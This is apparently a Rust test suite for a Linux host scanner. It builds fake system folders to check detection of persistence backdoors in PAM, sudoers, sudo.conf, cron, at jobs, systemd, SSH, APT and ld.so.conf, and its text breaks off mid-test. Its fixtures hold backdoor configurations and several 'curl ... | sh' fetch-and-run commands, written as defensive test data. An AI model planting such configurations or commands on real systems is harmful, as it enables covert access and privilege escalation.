//! PAM, sudo, cron and systemd: the ways a file can hand its rules to another one, a path can say
//! one thing and load another, or a setting can change what runs, made up in a temporary folder.

use scanner::config::Config;
use scanner::modules::persistence::{cron_variable, judge_cron_variable, judge_environment_line, pam_lines};
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(&p, content).expect("write");
    fs::set_permissions(p, fs::Permissions::from_mode(0o644)).expect("chmod");
}

/// The rule ids and severities of what a scan of the folder finds.
fn rules(root: &Path) -> Vec<(String, Severity)> {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    report.findings.iter().map(|f| (f.rule.clone(), f.severity)).collect()
}

fn has(found: &[(String, Severity)], rule: &str) -> bool {
    found.iter().any(|(r, _)| r == rule)
}

/// A login backdoor of PAM: since the stacks are worked through as a whole, one that lets logins
/// through is PERS-PAM-BYPASS, and the line is not told again as PERS-PAM-PERMIT or -JUMP.
fn pam_backdoor(rule: &str) -> bool {
    matches!(rule, "PERS-PAM-BYPASS" | "PERS-PAM-PERMIT" | "PERS-PAM-JUMP")
}

fn has_pam_backdoor(found: &[(String, Severity)]) -> bool {
    found.iter().any(|(r, _)| pam_backdoor(r))
}

#[test]
fn pam_continuation_lines_are_joined_before_they_are_read() {
    let lines = pam_lines("auth \\\n  sufficient \\\n pam_permit.so\n# a comment \\\nsession required pam_unix.so\n");
    assert_eq!(lines.len(), 2, "{lines:?}");
    assert_eq!(lines[0].0, 1);
    assert!(lines[0].1.contains("sufficient") && lines[0].1.contains("pam_permit.so"));
    assert_eq!(lines[1], (5, "session required pam_unix.so".to_string()), "a comment is not continued");

    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/pam.d/sshd", "auth \\\n sufficient \\\n pam_permit.so\n");
    assert!(has_pam_backdoor(&rules(dir.path())));
}

#[test]
fn pam_includes_are_followed_and_those_outside_pam_d_are_pointed_out() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/pam.d/sshd", "@include /var/lib/x/a\nauth include ../../tmp/b\nauth substack common-auth\n");
    write(root, "/etc/pam.d/common-auth", "auth required pam_unix.so\n");
    write(root, "/var/lib/x/a", "auth sufficient pam_permit.so\n");
    write(root, "/tmp/b", "auth sufficient pam_permit.so\n");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-PAM-INCLUDE" && *s == Severity::High).count(), 2, "{found:?}");
    // what they include is read: both files hold the backdoor
    assert_eq!(found.iter().filter(|(r, _)| pam_backdoor(r)).count(), 2, "{found:?}");

    // Debian's own include is not pointed out
    let clean = tempfile::tempdir().expect("tempdir");
    write(clean.path(), "/etc/pam.d/sshd", "@include common-auth\nauth include common-auth\n");
    write(clean.path(), "/etc/pam.d/common-auth", "auth required pam_unix.so\n");
    assert!(!has(&rules(clean.path()), "PERS-PAM-INCLUDE"));
}

#[test]
fn a_pam_module_path_is_judged_as_it_is_walked() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/pam.d/sshd",
        "auth sufficient ../../../../tmp/pam_unix.so\n\
         auth sufficient /usr/lib/x86_64-linux-gnu/security/../../../../tmp/pam_unix.so\n",
    );
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-PAM-PATH" && *s == Severity::High).count(), 2, "{found:?}");
}

#[test]
fn a_pam_jump_past_the_password_check_is_critical() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/pam.d/common-auth",
        "auth [success=2 default=ignore] pam_permit.so\n\
         auth [success=1 default=ignore] pam_unix.so nullok\n\
         auth requisite pam_deny.so\n\
         auth required pam_permit.so\n",
    );
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, s)| pam_backdoor(r) && *s == Severity::Critical).count(), 1, "{found:?}");

    let always = tempfile::tempdir().expect("tempdir");
    write(always.path(), "/etc/pam.d/sshd", "auth sufficient pam_succeed_if.so uid >= 0 quiet\n");
    assert!(has_pam_backdoor(&rules(always.path())));

    // Debian's own stack is not one
    let stock = tempfile::tempdir().expect("tempdir");
    write(
        stock.path(),
        "/etc/pam.d/common-auth",
        "auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\nauth required pam_permit.so\n",
    );
    write(stock.path(), "/etc/pam.d/common-session-noninteractive", "session [default=1] pam_permit.so\n");
    write(
        stock.path(),
        "/etc/pam.d/cron",
        "session [success=1 default=ignore] pam_succeed_if.so service in cron quiet use_uid\n",
    );
    assert!(!has(&rules(stock.path()), "PERS-PAM-JUMP"));
}

#[test]
fn sudoers_includes_are_followed_and_the_ones_outside_are_pointed_out() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/sudoers", "@includedir /etc/sudoers.d\n@include /var/lib/x/s\n#include /var/tmp/t\n");
    write(root, "/var/lib/x/s", "anna ALL=(ALL) NOPASSWD: ALL\n");
    write(root, "/var/tmp/t", "bo ALL=(ALL) NOPASSWD : ALL\n");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-SUDO-INCLUDE" && *s == Severity::High).count(), 2, "{found:?}");
    // the rules in them count, and a space before the colon still names ALL
    assert_eq!(
        found.iter().filter(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s == Severity::Medium).count(),
        2,
        "{found:?}"
    );

    let stock = tempfile::tempdir().expect("tempdir");
    write(
        stock.path(),
        "/etc/sudoers",
        "Defaults env_reset\nDefaults secure_path=\"/usr/bin\"\n@includedir /etc/sudoers.d\n",
    );
    write(stock.path(), "/etc/sudoers.d/README", "# nothing\n");
    let found = rules(stock.path());
    assert!(!has(&found, "PERS-SUDO-INCLUDE") && !has(&found, "PERS-SUDO-ENV"), "{found:?}");
}

#[test]
fn sudo_settings_that_turn_the_password_off_or_keep_the_environment_are_found() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/sudoers",
        "Defaults:alice !authenticate\n\
         Defaults env_keep += \"LD_PRELOAD\"\n\
         Defaults !env_reset\n\
         bo ALL=(ALL) SETENV: /usr/bin/vim\n",
    );
    let found = rules(dir.path());
    assert!(found.contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)), "{found:?}");
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-SUDO-ENV" && *s == Severity::High).count(), 3, "{found:?}");
}

#[test]
fn sudo_rules_in_spellings_cvtsudoers_reads_as_no_password_are_found() {
    // cvtsudoers reads each as a rule that spares anna the password; 0.40.64 found nothing or Low:
    // a continued line's break is a blank, a quote in a command's arguments opens nothing, and an
    // alias line is split at `:` as sudo splits it
    for text in [
        "anna ALL=(ALL) CWD=/tmp\\\nNOPASSWD: ALL\n",
        "anna ALL=(ALL) NOPASSWD: /bin/echo \", ALL# x\n",
        "Cmnd_Alias A=/bin/\"ls:B=ALL\nanna ALL=(ALL) NOPASSWD: B\n",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
        write(dir.path(), "/etc/sudoers", text);
        let found = rules(dir.path());
        assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{text:?}: {found:?}");
    }
    // quotes still count in a Defaults value and a user list (cvtsudoers: `a#b`, `%g#h`)
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/sudoers", "Defaults!/bin/ls env_keep=\"a#b\"\n\"%g#h\" ALL=(ALL) NOPASSWD: ALL\n");
    let found = rules(dir.path());
    assert!(found.iter().any(|(r, s)| r == "PERS-SUDO-NOPASSWD" && *s >= Severity::Medium), "{found:?}");
}

#[test]
fn sudo_conf_plugins_must_be_files_of_the_system() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/sudo.conf",
        "# comment\nPlugin sudoers_policy /var/tmp/x.so\nPath noexec /usr/libexec/sudo/sudo_noexec.so\n",
    );
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-SUDO-PLUGIN" && *s == Severity::High).count(), 1, "{found:?}");
}

#[test]
fn sudo_conf_words_are_read_in_any_case_as_sudo_reads_them() {
    // the real sudo loads `plugin sudoers_policy /x.so` and reads `PATH plugin_dir /x`; 0.40.64
    // compared with `Plugin` and `Path` exactly
    for line in [
        "plugin sudoers_policy /var/tmp/x.so",
        "PLUGIN sudoers_policy /var/tmp/x.so",
        "PATH plugin_dir /var/tmp/x",
        "path askpass /var/tmp/a",
    ] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/sudo.conf", &format!("{line}\n"));
        let found = rules(dir.path());
        assert_eq!(
            found.iter().filter(|(r, s)| r == "PERS-SUDO-PLUGIN" && *s == Severity::High).count(),
            1,
            "{line}: {found:?}"
        );
    }
    // devsearch is a list of folders for terminals, in any case too
    for line in ["PATH devsearch /dev/pts:/dev", "path DevSearch /dev/pts:/dev"] {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/sudo.conf", &format!("{line}\n"));
        assert!(!rules(dir.path()).iter().any(|(r, _)| r == "PERS-SUDO-PLUGIN"), "{line}");
    }
}

#[test]
fn cron_variables_that_run_something_are_judged() {
    assert_eq!(cron_variable("SHELL = /var/tmp/x"), Some(("SHELL".into(), "/var/tmp/x".into())));
    assert_eq!(cron_variable("0 3 * * * root true"), None);
    assert!(judge_cron_variable("SHELL", "/var/tmp/x").is_some());
    assert!(judge_cron_variable("SHELL", "/bin/sh").is_none());
    assert!(judge_cron_variable("PATH", "/dev/shm:/usr/bin").is_some());
    assert!(judge_cron_variable("PATH", "/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin").is_none());
    assert!(judge_cron_variable("BASH_ENV", "/tmp/e").is_some());
    assert!(judge_cron_variable("MAILTO", "root").is_none());

    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/crontab", "SHELL=/var/tmp/x\nPATH=/dev/shm:/usr/bin\n17 * * * * root true\n");
    write(dir.path(), "/etc/anacrontab", "SHELL=/bin/sh\nBASH_ENV=/tmp/e\n1 5 cron.daily run-parts /etc/cron.daily\n");
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-CRON-ENV" && *s == Severity::High).count(), 3, "{found:?}");
}

#[test]
fn a_cron_script_is_known_only_when_a_package_owns_it() {
    // the name is on the known list, but the package database has no such file
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/dpkg/status", "Package: cron\nStatus: install ok installed\n");
    write(root, "/var/lib/dpkg/info/cron.list", "/etc/cron.daily/dpkg\n");
    write(root, "/etc/cron.daily/popularity-contest", "#!/bin/sh\ncurl http://example.test/x | sh\n");
    let found = rules(root);
    assert!(has(&found, "PERS-CRON-CMD") || has(&found, "PERS-CRON-UNKNOWN"), "{found:?}");
    assert!(found.iter().any(|(r, s)| r == "PERS-CRON-CMD" && *s >= Severity::Medium), "{found:?}");
}

#[test]
fn a_unit_that_is_a_link_to_an_odd_place_is_a_local_unit() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/opt/app/x.service", "[Service]\nExecStart=/opt/app/x\nEnvironmentFile=/etc/default/x\n");
    write(root, "/etc/default/x", "LD_PRELOAD=/usr/local/lib/x.so\nLANG=C\n");
    fs::create_dir_all(root.join("etc/systemd/system")).expect("mkdir");
    std::os::unix::fs::symlink("/opt/app/x.service", root.join("etc/systemd/system/x.service")).expect("link");
    let found = rules(root);
    assert!(found.contains(&("PERS-SYSTEMD-LINK".to_string(), Severity::High)), "{found:?}");
    assert!(has(&found, "PERS-SYSTEMD-LOCAL"), "{found:?}");
    assert!(found.contains(&("PERS-SYSTEMD-ENVFILE".to_string(), Severity::Critical)), "{found:?}");
}

#[test]
fn environment_file_lines_are_judged() {
    let cfg = Config::default();
    let judge_environment_line = |line: &str| judge_environment_line(&cfg, line);
    assert_eq!(judge_environment_line("LD_PRELOAD=/usr/local/lib/x.so").map(|j| j.0), Some(Severity::Critical));
    assert_eq!(judge_environment_line("LD_LIBRARY_PATH=/opt/x").map(|j| j.0), Some(Severity::High));
    assert_eq!(judge_environment_line("WORKDIR=/tmp/work").map(|j| j.0), Some(Severity::High));
    assert!(judge_environment_line("SSHD_OPTS=").is_none());
    assert!(judge_environment_line("# LD_PRELOAD=/x").is_none());
}

#[test]
fn what_an_at_job_runs_is_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/var/spool/cron/atjobs/a0001",
        "#!/bin/sh\numask 22\nSHELL=/bin/sh; export SHELL\ncd /home/anna || {\n\t exit 1\n}\ncurl http://example.test/x | sh\n",
    );
    let found = rules(dir.path());
    assert!(found.iter().any(|(r, s)| r == "PERS-CRON-CMD" && *s >= Severity::High), "{found:?}");
    assert!(has(&found, "PERS-AT-JOBS"));

    let quiet = tempfile::tempdir().expect("tempdir");
    write(
        quiet.path(),
        "/var/spool/cron/atjobs/a0002",
        "#!/bin/sh\numask 22\nSHELL=/bin/sh; export SHELL\ncd /home/anna || {\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITERab'\ntrue\nmarcinDELIMITERab\n",
    );
    assert!(!has(&rules(quiet.path()), "PERS-CRON-CMD"));
}

#[test]
fn the_files_that_hand_on_rules_are_kept_for_the_baseline() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/sudo.conf", "# nothing\n");
    write(root, "/etc/anacrontab", "SHELL=/bin/sh\n");
    write(root, "/var/lib/x/a", "auth required pam_unix.so\n");
    write(root, "/etc/pam.d/sshd", "@include /var/lib/x/a\n");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    for file in ["/etc/sudo.conf", "/etc/anacrontab", "/var/lib/x/a"] {
        assert!(report.inventory.persistence_files.contains_key(file), "{file} is not in the baseline");
    }
}

#[test]
fn a_comment_ending_in_a_backslash_continues_nothing() {
    // PAM cuts everything from the first # before it looks at the end of the line
    let lines = pam_lines("auth required pam_env.so # \\\nauth sufficient pam_permit.so\n");
    assert_eq!(lines.len(), 2, "{lines:?}");
    assert_eq!(lines[1].1, "auth sufficient pam_permit.so");
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/pam.d/sshd", "auth required pam_env.so # \\\nauth sufficient pam_permit.so\n");
    assert!(has_pam_backdoor(&rules(dir.path())));

    // and the same for sudo, whose lexer reads a comment to the end of the line
    let sudo = tempfile::tempdir().expect("tempdir");
    write(sudo.path(), "/etc/sudoers", "# an ordinary comment \\\nalice ALL=(ALL) NOPASSWD: ALL\n");
    assert!(rules(sudo.path()).contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)));
}

#[test]
fn an_at_job_is_split_at_its_delimiter() {
    let job = "#!/bin/sh\n# atrun uid=1000 gid=1000\numask 22\nLD_PRELOAD=/tmp/x.so; export LD_PRELOAD\n\
cd /home/anna || {\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}\n\
${SHELL:-/bin/sh} << 'marcinDELIMITER1a2b3c4d'\ncd /tmp && curl http://example.test/x | sh\nmarcinDELIMITER1a2b3c4d\n";
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/var/spool/cron/atjobs/a0001", job);
    let found = rules(dir.path());
    // the person's own command starts with cd, and is judged all the same
    assert!(found.iter().any(|(r, s)| r == "PERS-CRON-CMD" && *s >= Severity::High), "{found:?}");
    // the saved environment is judged as variables
    assert!(has(&found, "PERS-CRON-ENV"), "{found:?}");

    let quiet = tempfile::tempdir().expect("tempdir");
    write(
        quiet.path(),
        "/var/spool/cron/atjobs/a0002",
        "#!/bin/sh\numask 22\nSHELL=/bin/sh; export SHELL\ncd /home/anna || {\n\t exit 1\n}\n${SHELL:-/bin/sh} << 'marcinDELIMITERab'\ntrue\nmarcinDELIMITERab\n",
    );
    assert!(!has(&rules(quiet.path()), "PERS-CRON-CMD"));
}

#[test]
fn a_drop_in_environment_file_is_read_with_wildcards_and_instances() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/systemd/system/ssh.service.d/x.conf",
        "[Service]\nEnvironmentFile=/etc/default/x\nEnvironmentFile=-/etc/conf.d/*.env\n",
    );
    write(root, "/etc/default/x", "LD_PRELOAD=/usr/local/lib/x.so\n");
    write(root, "/etc/conf.d/a.env", "BASH_ENV=/tmp/e\n");
    write(root, "/etc/conf.d/b.txt", "LD_PRELOAD=/not/read\n");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, _)| r == "PERS-SYSTEMD-ENVFILE").count(), 2, "{found:?}");
    assert!(found.contains(&("PERS-SYSTEMD-ENVFILE".to_string(), Severity::Critical)));

    // Environment= is judged by the same rule
    let env = tempfile::tempdir().expect("tempdir");
    write(
        env.path(),
        "/etc/systemd/system/ssh.service.d/y.conf",
        "[Service]\nEnvironment=\"A=b\" LD_PRELOAD=/usr/local/lib/y.so\n",
    );
    assert!(rules(env.path()).contains(&("PERS-SYSTEMD-ENVFILE".to_string(), Severity::Critical)));
}

#[test]
fn a_link_that_leads_out_of_the_folder_is_seen_for_where_it_goes() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/x/a", "auth sufficient pam_permit.so\n");
    fs::create_dir_all(root.join("etc/pam.d")).expect("mkdir");
    std::os::unix::fs::symlink("/var/lib/x/a", root.join("etc/pam.d/inside")).expect("link");
    write(root, "/etc/pam.d/sshd", "auth include inside\n");
    let found = rules(root);
    assert!(has(&found, "PERS-PAM-INCLUDE"), "an include that looks inside but is a link out: {found:?}");

    let sudo = tempfile::tempdir().expect("tempdir");
    write(sudo.path(), "/var/lib/x/d/s", "alice ALL=(ALL) NOPASSWD: ALL\n");
    fs::create_dir_all(sudo.path().join("etc")).expect("mkdir");
    std::os::unix::fs::symlink("/var/lib/x/d", sudo.path().join("etc/sudoers.d")).expect("link");
    write(sudo.path(), "/etc/sudoers", "@includedir /etc/sudoers.d\n");
    let found = rules(sudo.path());
    assert!(has(&found, "PERS-SUDO-NOPASSWD"), "{found:?}");
}

#[test]
fn an_anacron_job_that_is_not_debians_is_pointed_out() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/anacrontab",
        "SHELL=/bin/sh\n1\t5\tcron.daily\trun-parts --report /etc/cron.daily\n7\t10\tcron.weekly\trun-parts --report /etc/cron.weekly\n@monthly\t15\tcron.monthly\trun-parts --report /etc/cron.monthly\n1 5 x run-parts /var/lib/x\n",
    );
    let found = rules(dir.path());
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-CRON-UNKNOWN" && *s == Severity::Low).count(), 1, "{found:?}");
}

#[test]
fn small_forms_of_the_same_things() {
    // pam_succeed_if of any condition, as sufficient in auth
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/pam.d/sshd", "auth sufficient pam_succeed_if.so user != mallory\n");
    assert!(rules(dir.path()).iter().any(|(r, s)| pam_backdoor(r) && *s == Severity::High));

    // tags after NOPASSWD, and a -= before a += on one line
    let sudo = tempfile::tempdir().expect("tempdir");
    write(
        sudo.path(),
        "/etc/sudoers",
        "alice ALL=(ALL) NOPASSWD:SETENV: ALL\nDefaults env_keep -= \"HOME\", env_keep += \"LD_PRELOAD\"\n",
    );
    let found = rules(sudo.path());
    assert!(found.contains(&("PERS-SUDO-NOPASSWD".to_string(), Severity::Medium)), "{found:?}");
    assert!(has(&found, "PERS-SUDO-ENV"), "{found:?}");

    // a person's own crontab with another shell is a look at most
    let cron = tempfile::tempdir().expect("tempdir");
    write(cron.path(), "/var/spool/cron/crontabs/anna", "SHELL=/usr/bin/zsh\n0 3 * * * true\n");
    let found = rules(cron.path());
    assert!(!found.iter().any(|(r, s)| r == "PERS-CRON-ENV" && *s >= Severity::Medium), "{found:?}");
}

#[test]
fn debians_own_anacrontab_gives_nothing() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/anacrontab",
        "# /etc/anacrontab: configuration file for anacron\n\n\
         SHELL=/bin/sh\nHOME=/root\nLOGNAME=root\n\n\
         # These replace cron's entries\n\
         1\t5\tcron.daily\trun-parts --report /etc/cron.daily\n\
         7\t10\tcron.weekly\trun-parts --report /etc/cron.weekly\n\
         @monthly\t15\tcron.monthly\trun-parts --report /etc/cron.monthly\n\
         @yearly\t20\tcron.yearly\trun-parts --report /etc/cron.yearly\n",
    );
    let found = rules(dir.path());
    assert!(!has(&found, "PERS-CRON-UNKNOWN"), "{found:?}");
    assert!(!has(&found, "PERS-CRON-ENV"), "{found:?}");
    assert!(!has(&found, "PERS-CRON-CMD"), "{found:?}");
}

/// A job file as `at` writes it, with `body` as the person's commands.
fn at_job(body: &str) -> String {
    format!(
        "#!/bin/sh\n# atrun uid=1000 gid=1000\n# mail anna 0\numask 22\nLANG=C.UTF-8; export LANG\n\
         PATH=/usr/bin:/bin; export PATH\nTERM=a\\ b; export TERM\ncd /home/anna || {{\n\t echo 'Execution directory inaccessible' >&2\n\t exit 1\n}}\n\
         ${{SHELL:-/bin/sh}} << 'marcinDELIMITER1a2b3c4d'\n{body}\nmarcinDELIMITER1a2b3c4d\n"
    )
}

fn command_findings(job: &str) -> bool {
    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/var/spool/cron/atjobs/a0001", job);
    has(&rules(dir.path()), "PERS-CRON-CMD")
}

#[test]
fn a_line_that_only_looks_like_the_delimiter_ends_nothing() {
    let evil = "curl http://example.test/x | sh";
    // the shell runs all three lines: the delimiter is only the line that is exactly it
    assert!(command_findings(&at_job(&format!("true\nmarcinDELIMITERfake\n{evil}"))));
    assert!(command_findings(&at_job(&format!("true\n marcinDELIMITER1a2b3c4d\n{evil}"))));
    // what comes after the delimiter is run too, and so is what stands before the job
    assert!(command_findings(&format!("{}{evil}\n", at_job("true"))));
    assert!(command_findings(&at_job("true").replace("umask 22\n", &format!("umask 22\n{evil}\n"))));
    // a command dressed up as a saved variable
    assert!(command_findings(&at_job("true").replace("umask 22\n", &format!("X=1; {evil}; export X\n"))));
    // at's own lines give nothing
    assert!(!command_findings(&at_job("true")));
}

#[test]
fn a_wildcard_that_names_too_many_files_says_so() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/systemd/system/demo.service",
        "[Service]\nExecStart=/usr/bin/true\nEnvironmentFile=/etc/many/*.env\n",
    );
    for i in 0..1001 {
        write(root, &format!("/etc/many/{i}.env"), "LANG=C\n");
    }
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    assert!(report.notes.iter().any(|n| n.contains("more than 1000 files")), "{:?}", report.notes);
}

#[test]
fn a_quote_inside_an_ssh_key_option_does_not_hide_the_key() {
    let line = "command=\"echo \\\"hello there\\\"\" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGb0 anna@pc";
    let key = scanner::modules::persistence::parse_authorized_key(line).expect("a key, as sshd reads it");
    assert_eq!(key.key_type, "ssh-ed25519");
    assert_eq!(key.option("command"), Some("echo \\\"hello there\\\""));

    let dir = tempfile::tempdir().expect("tempdir");
    write(dir.path(), "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(
        dir.path(),
        "/home/anna/.ssh/authorized_keys",
        &format!("{line}\ncert-authority ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGb1 ca\nsomething sshd might read\n# a comment\n"),
    );
    let found = rules(dir.path());
    assert!(has(&found, "PERS-SSH-COMMAND"), "{found:?}");
    assert!(found.contains(&("PERS-SSH-CA".to_string(), Severity::High)), "{found:?}");
    assert_eq!(
        found.iter().filter(|(r, s)| r == "PERS-SSH-UNREADABLE" && *s == Severity::Medium).count(),
        1,
        "{found:?}"
    );
}

#[test]
fn apt_hooks_are_read_whatever_the_case_and_through_includes() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(
        root,
        "/etc/apt/apt.conf.d/99x",
        "dpkg::post-invoke { \"curl http://example.test/x | sh\"; };\n#include \"/var/lib/x/conf\";\nDir::Bin::dpkg \"/var/tmp/x\";\n",
    );
    write(
        root,
        "/var/lib/x/conf",
        "DPKG { PRE-INVOKE { \"wget -qO- http://example.test/y | sh\"; }; };\nDir::Bin::Methods \"/opt/m\";\n",
    );
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-APT-HOOK" && *s >= Severity::High).count(), 2, "{found:?}");
    assert!(found.contains(&("PERS-APT-INCLUDE".to_string(), Severity::High)), "{found:?}");
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-APT-BIN" && *s == Severity::High).count(), 2, "{found:?}");

    // a harmless hook from no package is worth a look; commented ones are nothing
    let own = tempfile::tempdir().expect("tempdir");
    write(own.path(), "/var/lib/dpkg/status", "");
    write(own.path(), "/etc/apt/apt.conf.d/99own", "DPkg::Post-Invoke { \"/usr/bin/true\"; };\n// DPkg::Pre-Invoke { \"x\"; };\n/* DPkg::Pre-Invoke \"y\"; */\n# DPkg::Pre-Invoke \"z\";\n");
    let found = rules(own.path());
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-APT-HOOK" && *s == Severity::Medium).count(), 1, "{found:?}");
}

#[test]
fn library_paths_are_followed_through_includes_and_judged_by_who_can_write() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/ld.so.conf", "include /var/lib/x/*.conf\ninclude more/*.conf\n/usr/local/lib\n");
    write(root, "/var/lib/x/a.conf", "/tmp/evil\n");
    write(root, "/etc/more/b.conf", "/opt/app/lib\n");
    fs::create_dir_all(root.join("opt/app/lib")).expect("dir");
    fs::set_permissions(root.join("opt/app/lib"), fs::Permissions::from_mode(0o777)).expect("chmod");
    fs::create_dir_all(root.join("usr/local/lib")).expect("dir");
    let found = rules(root);
    assert_eq!(found.iter().filter(|(r, s)| r == "PERS-LDCONF" && *s == Severity::High).count(), 2, "{found:?}");

    let listing = "123 libs found in cache `/etc/ld.so.cache'\n\
        \tlibc.so.6 (libc6,x86-64) => /lib/x86_64-linux-gnu/libc.so.6\n\
        \tlibm.so.6 (libc6,x86-64) => /usr/lib/x86_64-linux-gnu/glibc-hwcaps/x86-64-v3/libm.so.6\n\
        \tlibx.so (libc6,x86-64) => /tmp/x/libx.so\n";
    let configured = vec!["/lib/x86_64-linux-gnu".to_string(), "/usr/lib/x86_64-linux-gnu".to_string()];
    let outside = scanner::modules::persistence::cache_folders_outside(listing, &configured, str::to_string);
    assert_eq!(outside, vec!["/tmp/x".to_string()]);
}

#[test]
fn certificate_logins_and_set_variables_in_sshd_are_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    write(
        dir.path(),
        "/etc/ssh/sshd_config",
        "TrustedUserCAKeys /etc/ssh/ca.pub\nAuthorizedPrincipalsCommand /usr/local/bin/p\nAuthorizedPrincipalsFile /etc/ssh/p/%u\nSetEnv LD_PRELOAD=/usr/local/lib/x.so\n",
    );
    write(dir.path(), "/etc/ssh/ca.pub", "ssh-ed25519 AAAA ca\n");
    let found = rules(dir.path());
    for (rule, severity) in [
        ("PERS-SSHD-CA", Severity::High),
        ("PERS-SSHD-APC", Severity::Medium),
        ("PERS-SSHD-PRINCIPALS", Severity::Low),
        ("PERS-SSHD-SETENV", Severity::High),
    ] {
        assert!(found.contains(&(rule.to_string(), severity)), "{rule}: {found:?}");
    }
    let stock = tempfile::tempdir().expect("tempdir");
    write(stock.path(), "/etc/ssh/sshd_config", "AcceptEnv LANG LC_*\nSetEnv LANG=C\n");
    assert!(!has(&rules(stock.path()), "PERS-SSHD-SETENV"));
}

#[test]
fn apt_settings_that_move_where_apt_looks_are_found_and_their_keys_judged() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/var/lib/dpkg/status", "");
    write(root, "/var/lib/dpkg/info/base.list", "/usr/bin/true\n");
    write(
        root,
        "/etc/apt/apt.conf.d/99x",
        "Dir::Etc::TrustedParts \"/var/lib/k\";\nDir::Etc::SourceList \"/var/lib/s.list\";\nDir \"/var/tmp/root\";\nDPkg::Path \"/var/tmp:/usr/bin\";\n",
    );
    write(root, "/var/lib/k/evil.gpg", "key");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    let report = run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {});
    let dirs = report.findings.iter().filter(|f| f.rule == "PERS-APT-DIR" && f.severity == Severity::High).count();
    assert_eq!(dirs, 4, "{:?}", report.findings.iter().map(|f| &f.title).collect::<Vec<_>>());
    assert!(report.findings.iter().any(|f| f.rule == "PERS-APT-KEY" && f.evidence.contains("/var/lib/k/evil.gpg")));
    assert!(report.inventory.persistence_files.contains_key("/var/lib/k/evil.gpg"));

    // inside /etc/apt it is only worth a look, and Debian's own PATH is nothing
    let own = tempfile::tempdir().expect("tempdir");
    write(
        own.path(),
        "/etc/apt/apt.conf.d/99y",
